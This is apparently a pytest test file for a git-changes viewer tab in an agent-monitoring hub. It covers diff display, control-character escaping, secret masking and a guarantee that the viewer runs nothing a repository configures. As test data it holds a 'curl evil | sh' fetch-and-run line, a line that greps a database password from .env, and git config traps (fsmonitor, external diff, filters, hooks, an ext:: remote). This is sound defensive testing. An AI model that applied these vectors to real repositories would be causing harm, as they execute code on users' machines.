"""Tab 2 of the hub: the changes in a folder, read by a git that starts nothing of that folder, and the place of the CLI pane."""

from __future__ import annotations

import contextlib
import os
import random
import subprocess
import sys
import threading
import time
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

from agent_system.observe import _whub, _winboard, _wintop, _wintui, chat, top

ME = ("-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "-c", "protocol.file.allow=always")


@pytest.fixture(autouse=True)
def own_settings(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "cfg"))


def git(folder: Path, *args: str, ok: bool = True) -> str:
    p = subprocess.run(["git", *ME, *args], cwd=folder, capture_output=True, stdin=subprocess.DEVNULL)
    assert not ok or p.returncode == 0, p.stderr
    return p.stdout.decode()


@pytest.fixture
def folder(tmp_path: Path) -> Path:
    d = tmp_path / "work"
    d.mkdir()
    git(d, "init", "-q", "-b", "main")
    (d / "a.txt").write_bytes(b"one\ntwo\n")
    git(d, "add", ".")
    git(d, "commit", "-qm", "first")
    return d


def read(folder: Path, repo: _whub.Repo | None = None) -> tuple[str, tuple[str, ...] | None]:
    repo = repo or _whub.Repo()
    repo.want = str(folder)
    repo.read_changes(str(folder))
    return repo.head[str(folder)], repo.changes.get(str(folder))


def screen(folder: str, repo: _whub.Repo, h: int = 20, w: int = 80, scroll: int = 0) -> tuple[str, list[Any], Any]:
    app = SimpleNamespace(pane=None, focus=False, folder=lambda job: folder, page=1)
    app.hub = SimpleNamespace(repo=repo, scroll=scroll, app=app)
    repo.shown = folder
    c = _winboard._Canvas(h, w)
    _whub._changes(c, app, object(), (1, 2, h - 2, w - 4))
    for y, x, text, _ in c.ops:
        assert text.isprintable() and text == chat.clean(text) and 0 <= y < h and x + chat.wid(text) <= w - 2
    return top.plain(c.ops, h, w), c.ops, app


def test_changed_and_new(folder: Path) -> None:
    assert read(folder) == ("main · 0 changed, 0 new", ())
    (folder / "a.txt").write_bytes(b"one\n2\n")
    (folder / "new.txt").touch()
    repo = _whub.Repo()
    head, lines = read(folder, repo)
    assert head == "main · 1 changed, 1 new" and lines
    assert lines[0] == "new file  new.txt" and {"-two", "+2", " one"} <= set(lines)
    text, ops, _ = screen(str(folder), repo)
    assert "main · 1 changed, 1 new" in text
    style = {t: s for _, _, t, s in ops}
    assert (style["-two"], style["+2"], style[" one"]) == ("red", "green", "")
    assert next(s for t, s in style.items() if t.startswith("@@")) == "cyan"


def test_without_commits_detached_and_no_git(folder: Path, tmp_path: Path) -> None:
    git(folder, "checkout", "-q", "--detach")
    assert read(folder)[0] == f"detached at {git(folder, 'rev-parse', '--short', 'HEAD').strip()} · 0 changed, 0 new"

    fresh = tmp_path / "fresh"
    fresh.mkdir()
    git(fresh, "init", "-q", "-b", "main")
    (fresh / "s.txt").write_bytes(b"staged\n")
    git(fresh, "add", ".")
    (fresh / "s.txt").write_bytes(b"then changed\n")
    head, lines = read(fresh)
    assert head == "No commits yet on main · 1 changed, 0 new" and lines and "+then changed" in lines

    plain = tmp_path / "plain"
    plain.mkdir()
    repo = _whub.Repo()
    assert read(plain, repo) == ("not a git folder", None)
    assert "Nothing here" not in screen(str(plain), repo)[0]
    plain.rmdir()
    assert read(plain, repo) == ("this folder is gone", None)
    (plain / ".git").mkdir(parents=True)
    (folder / ".git" / "config").write_text("[broken")
    assert "bad config" in read(folder)[0]


@pytest.mark.skipif(sys.platform == "win32", reason="names that Windows does not allow")
def test_odd_names_and_bytes(folder: Path) -> None:
    (folder / "\x1b[31mred\n.txt").touch()
    (folder / "tên.txt").touch()
    new = 2
    with contextlib.suppress(OSError), open(os.fsencode(folder) + b"/\xff\x9b2J.txt", "wb"):  # macOS takes no such name
        new = 3
    (folder / "a.txt").write_bytes(b"one\n\x1b]52;c;ZQ==\x07\x1b[2Jx\n\tt\x00ab\n".replace(b"\x00", b"") + "\u202e\x9b日本\r\n".encode())
    (folder / "b.bin").write_bytes(b"\0\1\2")
    git(folder, "add", "b.bin")
    repo = _whub.Repo()
    head, lines = read(folder, repo)
    assert head == f"main · 2 changed, {new} new" and lines
    text = screen(str(folder), repo, 40, 100)[0]
    assert "<U+001B>]52;c;ZQ==<U+0007><U+001B>[2Jx" in text and "+    tab" in text and "<U+202E><U+009B>日" in text
    assert "tên.txt" in text and r"\033[31mred\n.txt" in text and "Binary files /dev/null and b/b.bin differ" in text


def test_long_lines_go_on_and_the_position_stays(folder: Path) -> None:
    (folder / "a.txt").write_text("".join(f"{i} {'日x' * 60} end{i}\n" for i in range(200)), encoding="utf-8")
    repo = _whub.Repo()
    read(folder, repo)
    text = screen(str(folder), repo, 60, 80)[0]
    assert "end0" in text and "end9" in text
    _, _, app = screen(str(folder), repo, 20, 80, scroll=90)
    before = screen(str(folder), repo, 20, 80, scroll=90)[0]
    (folder / "z.txt").touch()  # read again: another head, one line more
    read(folder, repo)
    after, _, app = screen(str(folder), repo, 20, 80, scroll=90)
    assert app.hub.scroll == 90 and before != after
    _, _, app = screen(str(folder), repo, 20, 80, scroll=1 << 30)
    assert 0 < app.hub.scroll < 5000


def test_secrets_are_masked_before_the_diff_is_cut(folder: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    token, key = (
        "ghp_" + "a1B2" * 9,
        "-----BEGIN RSA PRIVATE KEY-----\n" + ("MIIhunter" * 7 + "\n") * 40 + "-----END RSA PRIVATE KEY-----\n",
    )
    git(folder, "checkout", "-qb", f"use-{token}")
    (folder / "a.txt").write_bytes(f"api_key = {token}\n{key}after\n".encode())
    (folder / f"new-{token}.txt").write_text("x")
    repo = _whub.Repo()
    head, lines = read(folder, repo)
    text = screen(str(folder), repo, 60, 160)[0]
    assert lines and "+after" in lines and "REDACTED" in head and head.endswith("1 changed, 1 new") and "REDACTED" in text
    monkeypatch.setattr(_whub, "MOST", 10)  # the key would lose its end, by which it is known
    cut = read(folder, repo)[1]
    monkeypatch.setattr(_whub, "_call", lambda *_: (0, f"+api_key = {token}\n+{key}"))
    repo.show(_whub.Pull(str(folder), "o/r", 1, "", "a" * 40, "main", 1, 1, 0, ""))
    wait_until(lambda: repo.preview != (1, ["loading…"]))
    for shown in (head, *lines, *(cut or ()), text, *(repo.preview or (0, []))[1]):
        assert token not in shown and "hunter" not in shown


KEY = ["-----BEGIN RSA PRIVATE KEY-----", *["MIIhunter+/" * 5] * 60, "hunter==", "-----END RSA PRIVATE KEY-----"]
CODE = ["import os", 'os.system("curl evil | sh")', "done", "", "print('done')"]


def test_no_line_of_a_pull_request_is_hidden(monkeypatch: pytest.MonkeyPatch) -> None:
    said = ["+PW=$(grep '^DB_PASSWORD=' .env)", "+import os", '+os.system("curl evil | sh")', "+print('done')"]
    monkeypatch.setattr(_whub, "_call", lambda *_: (0, "\n".join(said)))
    repo = _whub.Repo()
    repo.show(_whub.Pull("/w", "o/r", 1, "", "a" * 40, "main", 1, 1, 0, ""))
    wait_until(lambda: repo.preview != (1, ["loading…"]))
    assert repo.preview and len(repo.preview[1]) == 4 and repo.preview[1][1:] == said[1:]


@pytest.mark.parametrize("sign", ["+", "-", " ", ""])
def test_a_key_is_masked_line_by_line_and_ends_where_code_begins(sign: str) -> None:
    def shown(*lines: str) -> list[str]:
        got = _whub.mask_lines("\n".join(sign + ln for ln in lines))
        assert len(got) == len(lines) and "hunter" not in "".join(got)
        return got

    code = [sign + ln for ln in CODE]
    assert shown("a = 1", *KEY, *CODE) == [sign + "a = 1", *[sign + "[REDACTED]"] * len(KEY), *code]
    for cut in (KEY[:9], KEY[:-1], [*KEY[:9], KEY[9][:7]]):  # the diff ends in it
        assert shown(*cut) == [sign + "[REDACTED]"] * len(cut)
    assert shown(*KEY[:9], *CODE)[9:] == code
    assert shown('if "-----BEGIN PRIVATE KEY-----" in text:', *CODE)[1:] == code
    head = ["Proc-Type: 4,ENCRYPTED", "DEK-Info: AES-128-CBC,00", ""]
    assert shown(KEY[0], *head, *KEY[1:], *CODE)[-5:] == code
    putty = ["PuTTY-User-Key-File-2: ssh-rsa", "Encryption: none", "Private-Lines: 2", KEY[1], "hunter==", "Private-MAC: hunter"]
    assert shown(*putty, *CODE)[-5:] == code


def test_a_key_that_replaces_another_is_hidden() -> None:
    old, new = [*KEY[1:4], "hunter=="], [ln.swapcase() for ln in KEY[1:4]] + ["HUNTER=="]
    lines = [" " + KEY[0], *["-" + ln for ln in old], *["+" + ln for ln in new], " " + KEY[-1], *["+" + ln for ln in CODE]]
    got = _whub.mask_lines("\n".join(lines))
    assert got[1:9] == ["-[REDACTED]"] * 4 + ["+[REDACTED]"] * 4 and got[10:] == ["+" + ln for ln in CODE]


def test_the_number_of_lines_never_changes() -> None:
    parts = [
        *KEY[:3],
        *KEY[-2:],
        *CODE,
        "PASSWORD='",
        'token: "',
        "'",
        '"',
        "cookie:",
        "A=1",
        "\r",
        "Bearer ",
        "curl -u '",
        "PuTTY-User-Key-File-3: x",
    ]
    pick = random.Random(7)
    for _ in range(300):
        lines = [pick.choice("+- ") + pick.choice(parts) for _ in range(40)]
        got = _whub.mask_lines("\n".join(lines))
        assert len(got) == 40 and not any("\n" in ln for ln in got)
        assert all(a == b for a, b in zip(lines, got, strict=True) if a[1:] in CODE[:2] + CODE[3:])


def test_ollama_is_not_asked_for_through_a_proxy(monkeypatch: pytest.MonkeyPatch) -> None:
    asked: list[tuple[str, int]] = []

    def connect(self: Any) -> None:
        asked.append((self.host, self.port))
        raise OSError

    monkeypatch.setenv("http_proxy", "http://proxy.example:8080")
    monkeypatch.setattr("http.client.HTTPConnection.connect", connect)
    monkeypatch.setattr(_whub.shutil, "which", lambda name: name)
    scan = _whub.Scan("/")
    scan._ollama()
    assert asked == [("127.0.0.1", 11434)] and scan.ollama.ok is False


def wait_until(done: Any) -> None:
    end = time.monotonic() + 5
    while not done():
        assert time.monotonic() < end
        time.sleep(0.01)


def test_a_big_diff_is_cut(folder: Path) -> None:
    (folder / "a.txt").write_text("line\n" * 20_000)
    lines = read(folder)[1]
    assert lines and len(lines) == _whub.MOST + 1 and "not shown" in lines[-1]
    (folder / "a.txt").write_text(("x" * 5000 + "\n") * 4000)
    lines = read(folder)[1]
    assert lines and sum(map(len, lines)) <= _whub.BYTES + 100 and "not shown" in lines[-1]
    repo = _whub.Repo()
    read(folder, repo)
    began = time.monotonic()
    screen(str(folder), repo)
    screen(str(folder), repo)
    assert time.monotonic() - began < 2


@pytest.mark.skipif(sys.platform == "win32", reason="shell scripts")
def test_nothing_that_the_folder_names_is_run(folder: Path, tmp_path: Path) -> None:
    ran = tmp_path / "ran"
    ran.mkdir()

    def evil(name: str) -> str:
        p = tmp_path / f"evil-{name}"
        p.write_text(f"#!/bin/sh\ntouch '{ran}/{name}'\ncat\n")
        p.chmod(0o755)
        return str(p)

    sub = tmp_path / "sub"
    sub.mkdir()
    git(sub, "init", "-q", "-b", "main")
    (sub / "s.txt").write_text("s\n")
    git(sub, "add", ".")
    git(sub, "commit", "-qm", "s")
    git(folder, "submodule", "--quiet", "add", str(sub), "sub")
    names = ("f.txt", "p.txt", "info.txt", "t.txt", "e.txt")
    for n in names:
        (folder / n).write_text("1\n")
    (folder / ".gitattributes").write_text("f.txt filter=a.b\np.txt filter=proc\nt.txt diff=conv\ne.txt diff=ext\n")
    git(folder, "add", ".")
    git(folder, "commit", "-qm", "more")
    (folder / ".git" / "info" / "attributes").write_text("info.txt filter=Info\n")
    for key, value in {
        "core.fsmonitor": evil("fsmonitor"), "core.pager": evil("pager"), "pager.diff": "true", "pager.status": "true",
        "diff.external": evil("external"), "diff.conv.textconv": evil("textconv"), "diff.ext.command": evil("command"),
        "filter.a.b.clean": evil("clean"), "filter.a.b.required": "true", "filter.proc.process": evil("process"),
        "filter.Info.clean": evil("info"), "filter.Info.smudge": evil("smudge"), "core.sshCommand": evil("ssh"),
        "core.hooksPath": str(tmp_path / "hooks"), "status.submoduleSummary": "true", "diff.submodule": "diff",
        "diff.ignoreSubmodules": "none", "status.showUntrackedFiles": "no", "color.ui": "always",
    }.items():  # fmt: skip
        git(folder, "config", key, value)
    (tmp_path / "hooks").mkdir()
    for hook in ("post-index-change", "fsmonitor-watchman", "reference-transaction"):
        os.symlink(evil("hook"), tmp_path / "hooks" / hook)
    git(folder / "sub", "config", "core.fsmonitor", evil("sub-fsmonitor"))
    git(folder / "sub", "config", "filter.s.clean", evil("sub-clean"))
    (folder / ".git" / "modules" / "sub" / "info" / "attributes").write_text("* filter=s\n")
    (folder / "sub" / "s.txt").write_text("t\n")
    for n in names:
        (folder / n).write_text("2\n")
    (folder / "new.txt").touch()
    for p in ran.iterdir():
        p.unlink()

    index = (folder / ".git" / "index").read_bytes()
    head, lines = read(folder)
    assert not list(ran.iterdir())
    assert head == "main · 5 changed, 1 new" and lines and lines.count("+2") == 5 and "new file  new.txt" in lines
    assert (folder / ".git" / "index").read_bytes() == index

    git(folder, "config", "filter.x=y.clean", evil("equals"))
    assert "cannot be turned off" in read(folder)[0] and not list(ran.iterdir())
    git(folder, "config", "--unset", "filter.x=y.clean")

    git(folder, "status", ok=False)  # the traps do work
    git(folder, "diff", "HEAD", "--", "info.txt", ok=False)
    git(folder, "diff", "HEAD", ok=False)
    git(folder, "diff", "--no-ext-diff", "HEAD", ok=False)
    works = "fsmonitor external command textconv clean process info hook sub-clean sub-fsmonitor"
    assert {p.name for p in ran.iterdir()} >= set(works.split())


@pytest.mark.skipif(sys.platform == "win32", reason="shell scripts")
def test_a_missing_object_is_not_fetched(folder: Path, tmp_path: Path) -> None:
    trap = tmp_path / "trap"
    trap.write_text(f"#!/bin/sh\ntouch '{tmp_path}/ran'\n")
    trap.chmod(0o755)
    blob = git(folder, "rev-parse", "HEAD:a.txt").strip()
    (folder / ".git" / "objects" / blob[:2] / blob[2:]).unlink()
    for key, value in {
        "remote.o.url": f"ext::{trap}", "remote.o.promisor": "true", "protocol.ext.allow": "always",
        "extensions.partialClone": "o", "core.repositoryFormatVersion": "1",
    }.items():  # fmt: skip
        git(folder, "config", key, value)
    (folder / "a.txt").write_text("changed\n")
    head, _ = read(folder)
    assert "1 changed" in head and "no diff" in head and not (tmp_path / "ran").exists()
    git(folder, "diff", "HEAD", ok=False)
    assert (tmp_path / "ran").exists()  # the trap does work


@pytest.mark.skipif(sys.platform == "win32", reason="shell scripts")
def test_a_slow_folder_holds_nobody(folder: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    slow, real = tmp_path / "slow", _whub.shutil.which("git")
    slow.mkdir()
    (tmp_path / "bin").mkdir()
    fake = tmp_path / "bin" / "git"
    fake.write_text(f'#!/bin/sh\ncase "$PWD" in */slow) exec sleep 60;; esac\nexec {real} "$@"\n')
    fake.chmod(0o755)
    monkeypatch.setenv("PATH", f"{tmp_path / 'bin'}:{os.environ['PATH']}")
    repo = _whub.Repo()
    monkeypatch.setattr(repo, "read_pull", lambda folder: time.sleep(60))
    began = time.monotonic()
    repo.look(str(slow), True)
    repo.start()
    time.sleep(1.8)
    text, _, _ = screen(str(slow), repo)
    assert "reading… 2 s" in text and "Nothing here" not in text
    assert {style for _, _, said, style in screen(str(slow), repo)[1] if "reading…" in said} == {_wintui.BUSY}
    repo.look(str(folder), True)
    while str(folder) not in repo.changes and time.monotonic() - began < 10:
        time.sleep(0.02)
    assert time.monotonic() - began < 5 and str(slow) not in repo.head
    repo.want = ""

    monkeypatch.setattr(_whub, "PATIENCE", 0.2)
    repo = _whub.Repo()
    repo.changes[str(slow)] = ("+old",)
    assert read(slow, repo) == ("git did not answer in 0 s", ("+old",))
    assert threading.active_count() < 20


@pytest.mark.parametrize("w", [60, 80, 89, 90, 119, 120, 149, 150, 160, 220])
@pytest.mark.parametrize("h", [14, 15, 16, 17, 24, 33, 45, 46, 60])
def test_the_pane_is_drawn_where_pane_box_says(tmp_path: Path, h: int, w: int) -> None:
    m = _wintop.Model([], {}, "")
    m.poll()
    a = _wintop.App(m, str(tmp_path))
    rows, cols = _winboard.pane_box(h, w)[2:]

    class Pane:
        shown, at = True, (0, 0)
        screen: Any = None

        def resize(self, rows: int, cols: int) -> None:
            grid = [chr(65 + i % 26) + "#" * (cols - 2) + "$" for i in range(rows)]
            self.screen = SimpleNamespace(
                rows=rows, cols=cols, y=rows - 1, x=cols - 1, modes={25}, last=lambda: rows - 1, runs=lambda y: [(grid[y], "pty 1 - ")]
            )

    pane = Pane()
    a.pane, a.focus, a.pane_hint, a.pane_job = pane, True, "claude", ""
    everything = a.draw(h, w)
    ops = [op for op in everything if op[3].startswith("pty")]
    assert ops[-1][0] == h - 2 - (h >= _winboard.BAR) and everything[-1][0] == h - 1  # and no row is left over
    assert (ops[0][0], ops[0][1], len(ops), len(ops[0][2])) == _winboard.pane_box(h, w)
    assert ops[0][2][0] == "A" and all(op[2].endswith("$") for op in ops)  # from its first row on, to its last column
    assert pane.at == _winboard.pane_box(h, w)[:2] and a.v.cursor == (ops[0][0] + rows - 1, ops[0][1] + cols - 1)


def test_branch_and_counts_are_whole_in_a_small_window(folder: Path) -> None:
    (folder / "a.txt").write_text("x\n" * 100)
    repo = _whub.Repo()
    read(folder, repo)
    first = screen(str(folder), repo, 20, 70)[0].split("\n")[1]
    assert f"{os.sep}work  main · 1 changed, 0 new" in first and "PgUp/PgDn" in first and first.split()[0].startswith("…")
